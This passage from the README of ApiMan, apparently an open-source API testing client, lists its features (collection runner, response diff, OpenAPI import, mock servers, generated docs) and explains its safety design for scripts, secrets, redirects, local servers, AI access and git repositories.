| **Runner** | Run a collection or folder, with iterations, delay, stop on failure, and live pass/fail results. Values scripts set carry to the next request (`/orders/{{orderId}}` chaining works), except ones that could change which server a request goes to. **Data files**: choose a CSV (header row, one row per iteration) or a JSON list of flat objects, and each row's columns become `{{variables}}` (above the environment, below `pm.variables`) and `pm.iterationData`. Scripts can steer the run with `pm.execution.setNextRequest(name)` (`null` ends the iteration; at most 10 000 extra requests per run) and `pm.execution.skipRequest()`. After a run, **Export report** saves an HTML report (one file, no scripts), JSON or JUnit; headers and bodies only if you tick them, with Authorization, cookies, tokens, secrets, passwords and API keys masked. Also from the command line (see above) |
| **Responses** | Pretty (highlighted JSON) / raw / preview views, headers, cookies, test results, script console, copy, save to file |
| **Diff** | Compare a response with the previous one, one you pinned, or **the same request sent with another environment** (staging vs prod) in one click, without switching environments. JSON is compared field by field (key order and formatting don't count; list items with an `id` are matched by it), with a line view too. Ignore noisy fields by name or path (`updatedAt, data.items[*].etag`); headers that change on every response (Date, request ids…) are skipped |
| **Import / export** | Postman collections v2.1, environments and globals, cURL commands (paste into the URL bar or use Import), export as JSON |
| **OpenAPI** | Import OpenAPI 3.x or Swagger 2.0 specs, JSON or YAML (drop, choose or paste). Each tag becomes a folder, and `{{baseUrl}}` comes from the spec's server. Requests get example bodies built from the schemas, path, query and header parameters (optional ones turned off), and auth (bearer, basic or API key, with OAuth 2 as a bearer token). Every request also gets **contract tests**: the status must be one the spec documents, and a 2xx body must have the schema's required fields. Run the collection in the Runner to check a live API against its spec |
| **Code** | cURL, HTTPie, PowerShell, JavaScript fetch, Python requests, Java HttpClient, Go net/http (secrets hidden by default) |
| **Your layout** | Drag the sidebar edge and the request/response divider (live size readout, arrow keys, double-click resets); maximise either pane; sidebar left, right or hidden (<kbd>Cmd/Ctrl+B</kbd>); side-by-side or stacked |
| **Appearance** | Light / dark / system theme, accent colour (presets or any colour), interface and code fonts, interface text size, code size, density, code line height, tab width, line wrapping: every size as a slider and an exact number |
| **Mock servers** | A collection's saved examples served on a local port (the collection's ⋯ menu → *Mock server…*). Requests are matched by method and path (`{{variables}}` and `:params` match any segment); pick an example with Postman's `x-mock-response-name` or `x-mock-response-code` header, or by its saved query. A delay tries your loading states, saved changes are served at once, and every hit is listed. **Save example** on a response adds one, and an imported OpenAPI spec comes with them |
| **Docs** | One static HTML page per collection (⋯ → *Docs (HTML page)…*): folders, requests, parameters, headers, bodies, a cURL line and saved examples, in light and dark. Tokens, passwords, API keys, cookies and secret variables are left out. Download it, or save it to `docs/` in the data folder and turn on GitHub Pages |
| **Streaming** | A `text/event-stream` answer (Server-Sent Events, LLM APIs) streams into the response pane as it arrives; **Stop** keeps what came. Pretty shows each event's name and data |
| **Network** | Settings → Network: **client certificates** (mutual TLS) per host, shown only to that host even across redirects; extra **trusted CA certificates**; and the **proxy**: the system's (`HTTPS_PROXY`, `NO_PROXY`), none, or your own with a bypass list. A wrong certificate or passphrase is said when you save |
| **Git layout** | Settings → Data: new collections as Postman v3 folders (one YAML file per request, small diffs in git). Convert any collection or environment either way from its ⋯ menu, and import a zipped v3 collection folder |
| **Comfort** | A command palette (<kbd>Cmd/Ctrl+K</kbd>) that finds any saved request, environment or action, filter, history, keyboard shortcuts (<kbd>Ctrl/Cmd+Enter</kbd> send, <kbd>Ctrl/Cmd+S</kbd> save, <kbd>/</kbd> filter), full keyboard navigation in the sidebar tree |

## Safety

- **Scripts are sandboxed.** Imported collections can contain scripts you didn't write. In ApiMan, every script runs in a Web Worker inside a sandboxed iframe whose Content-Security-Policy is `default-src 'none'`. A script can't make network requests of its own, can't read ApiMan's storage or the page, and is stopped after 5 seconds, so an endless loop can't freeze the app.
- **`pm.sendRequest` goes through ApiMan, under its rules.** The script only describes the request; ApiMan checks it and sends it. Without asking, a script may only call the servers its own collection uses (the request being run, or any saved request in the collection, resolved with your saved variables). For any other server, Send asks you once per server per collection until you close ApiMan, showing the full URL; the runner and `server.py run` refuse it (unless you allowed that server with Send earlier in the session) and say so in the Console. ApiMan adds nothing to the request: only the headers the script set are sent, never your auth or cookies, and redirects aren't followed. A script can make at most 10 requests per run, each gets 30 seconds, and a script that waits for them is still stopped after 60 seconds in total. Every call is listed in the Console, with a warning when it goes over plain `http://`.
- **Scripts can't quietly send your request elsewhere.** If a pre-request script changes which server a request goes to, ApiMan asks before sending it there with your auth. In the runner, where there's no one to ask, it blocks the request, and a value a script sets is only carried to the next request if it can't change any request's server: ApiMan puts a hostile test value in its place in every saved URL, under every environment, and checks that no destination moves (path and query values pass, host, port and scheme values don't). If a script changes or deletes variables in a way that would send any saved request to a different server, you're asked before the change is saved (the check resolves every request's URL, so variable names don't matter). Every variable a script changes is listed in the Console.
- **Automation runs your project's code, only when you click Run.** A Robot Framework project is code (its Python libraries and its own `.venv` run with your permissions), so ApiMan runs one only when you start it from the Automation screen, never on its own (listing a project reads its files and runs nothing), and only projects in your data folder or folders you linked yourself. Zips are unpacked into the data folder only after every path is checked. Values from environments reach Robot in a temporary file only you can read, deleted when the run ends, never on the command line. Run logs stay in `<data>/.apiman/` (owner-only, ignored by git), and Robot's report and log are shown in a sandbox that can't reach ApiMan's API.
- **Monitors read your CI, nothing else.** Workflow files ApiMan writes carry a marker line, and ApiMan never edits or deletes a file without it. Run results are read with a GitHub or GitLab token you pass with each request (never saved, logged or put in an error message), only over HTTPS from api.github.com, gitlab.com or the server you configured; every address must be public unless it's that server, redirects are followed only to the provider's own artifact storage (without the token), and answers and artifact zips are size-capped and read in memory, never unpacked to disk.
- **Imported methods are validated.** HTTP methods from imported files are checked, and generated shell code quotes every value.
- **Credentials never follow a redirect to another site.** When a redirect changes the scheme, host or port, only harmless headers (Accept, Accept-Language, Accept-Encoding, User-Agent, Content-Type) are kept, and the response tells you which ones were removed. HTTPS is never downgraded to HTTP.
- **Only ApiMan can use the local server.** It listens on `127.0.0.1` only, and it rejects requests from other websites (Origin check) and DNS-rebinding attempts (Host check). It serves only its own files. The one page that accepts a link from another site is `oauth-callback.html`, where an OAuth provider sends you back after sign-in; it holds no data or session token and only passes the sign-in code to your ApiMan tab.
- **OAuth tokens stay out of your files.** Access and refresh tokens live only in the browser tab's session, never in collection files or exports (Postman saves them into the collection). OAuth settings are resolved from your saved variables, so a script can't point the token request, and your client secret, at another server. Token URLs must use HTTPS unless they're on this computer.
- **Secrets stay hidden on screen.** Mark environment or collection variables as Secret to mask them. Generated code hides tokens by default.
- **Secrets stay out of git-layout files.** A Secret variable's value is never written to a v3 collection or `*.environment.yaml` file, whichever way it gets there (saving, renaming, converting either way); it lives in `.apiman/secrets.json`, owner-only and ignored by git, and exports leave it out. What the page sends can't steer where the server writes: the private data that maps a collection to its files never leaves the server, and every save works it out again from the folder.
- **You're warned about plain HTTP.** If credentials go over `http://` to a non-local host, the response says so.
- **Response previews are inert.** HTML previews render with scripts and network access disabled.
- **The demo shop only serves made-up data.** It listens on `127.0.0.1` (port 5610, or any free one), answers only to
  `127.0.0.1`/`localhost`, keeps its orders in memory, runs nothing and makes no requests. It starts only once you've
  chosen Try the demo (and at launch while its environment is in your data folder).
- **Mock servers only serve.** They listen on `127.0.0.1`, run no scripts and make no requests, and allow browser calls (CORS) only from pages on this computer, so another website can't read your examples.
- **Client certificates go only to their host.** Each request picks its TLS settings by host on every hop of a redirect, so a certificate is never shown to another server. Certificate paths, the proxy and passphrases live in the data folder's private `.apiman/network.json` (owner-only, never in git), and a passphrase is never sent back to the page.
- **Docs leave secrets out.** Secret-looking headers, query values, JSON body fields, auth values and variables are masked in generated docs, and the page carries a policy that runs no scripts. Only ApiMan's own docs pages are written, and only into `docs/`.
- **AI apps get in only with a token, and never see secrets.** The MCP endpoint (`/mcp`) is on the same local-only server and behind the same Host and Origin checks, and needs its own bearer token: not the page's, kept owner-only in your home folder (outside the data folder, so nothing imported can plant one), and replaceable at any time. Every tool result, resource and prompt is masked in one place before it leaves, whichever tool produced it: saved Secret values, auth credentials and secret-looking fields show as `•••`. An assistant's extra variables can't replace a variable the auth depends on or change where a request goes. Setting ApiMan up in an AI app changes only ApiMan's own entry in that app's file, and never writes through a link that leads outside the folder the file belongs in.
- **AI is off until you connect a model, and keys stay in your system's keychain.** Nothing is sent to an AI provider until you set one up and use a feature, and each feature has its own off switch. An API key is kept only in the operating system's credential store (Keychain, Credential Manager, the Linux keyring) or read from the environment: never in ApiMan's files or your data folder, never sent back to the page, never logged or put in an error. Requests go only to the provider's own address; a custom address must be https (plain http only for this computer, so a local Ollama works), comes only from settings kept outside the data folder (an imported collection can't add or move a provider), and redirects are never followed. Before anything leaves, saved secret values, credentials in headers and URLs, and password and token fields are hidden (`•••`). With a local model nothing leaves your computer. Details: [`docs/ai.md`](docs/ai.md).
- **Your collections stay off GitHub.** `collections/` is git-ignored, because collections usually hold tokens.
- **A repository can't turn git against you.** A data folder's repository may come from someone else, so ApiMan treats it as untrusted: showing changes, diffs and history never runs anything the repository configures (its fsmonitor, pager, diff and filter programs, hooks), its credential helpers and SSH command are never used, only `https://` and ssh remotes are reached, a repository whose config would weaken TLS or add a proxy is refused for network operations, and nothing a request names (file, branch, remote, commit) can become a git option or leave the data folder. git never prompts (a missing sign-in is reported, not waited on), every git command has a time and size limit, and URL credentials are masked in everything shown. Committing, switching, pulling and pushing run the repository's hooks, as git itself does; fetching and creating or deleting a branch run none. Details: [`docs/git-api.md`](docs/git-api.md).
- **GitHub and GitLab tokens stay with git.** Sign-in tokens live only in git's credential helper (your keychain or credential manager), passed to it on stdin, never written to ApiMan's files, a command line, a remote URL, a log or anything shown. ApiMan only talks to github.com, gitlab.com and servers you added in its settings (which live outside the data folder), over HTTPS, and never follows a redirect to another site with your token. Names, branches and links from the provider are checked like anything you type before they reach git: a hostile branch name can't become a git option. Cloning runs no hooks (not even your own), fetches no submodules, and puts no credentials in the remote URL. Details: [`docs/hosting-api.md`](docs/hosting-api.md).

## Roadmap

What's coming next, and how to ask for something: [docs/ROADMAP.md](docs/ROADMAP.md). Ideas and bug reports are welcome in [Issues](../../issues).

## Code signing policy

Windows code signing is on the way. The [code signing policy](CODE_SIGNING_POLICY.md) says how it works, who
approves each release, what ApiMan connects to (privacy), and how to remove it.

## License

ApiMan is [MIT licensed](LICENSE). The parts it bundles keep their own licenses:

Fonts: Geist and Geist Mono (SIL Open Font License, `fonts/OFL.txt`). Editor: CodeMirror 5 (MIT, `vendor/CODEMIRROR-LICENSE`). Reports: ReportWright (MIT, `vendor/reportwright/LICENSE`, its fonts and HarfBuzz listed in `vendor/reportwright/THIRD-PARTY-NOTICES.md`). All are bundled, so ApiMan never loads anything from a CDN.
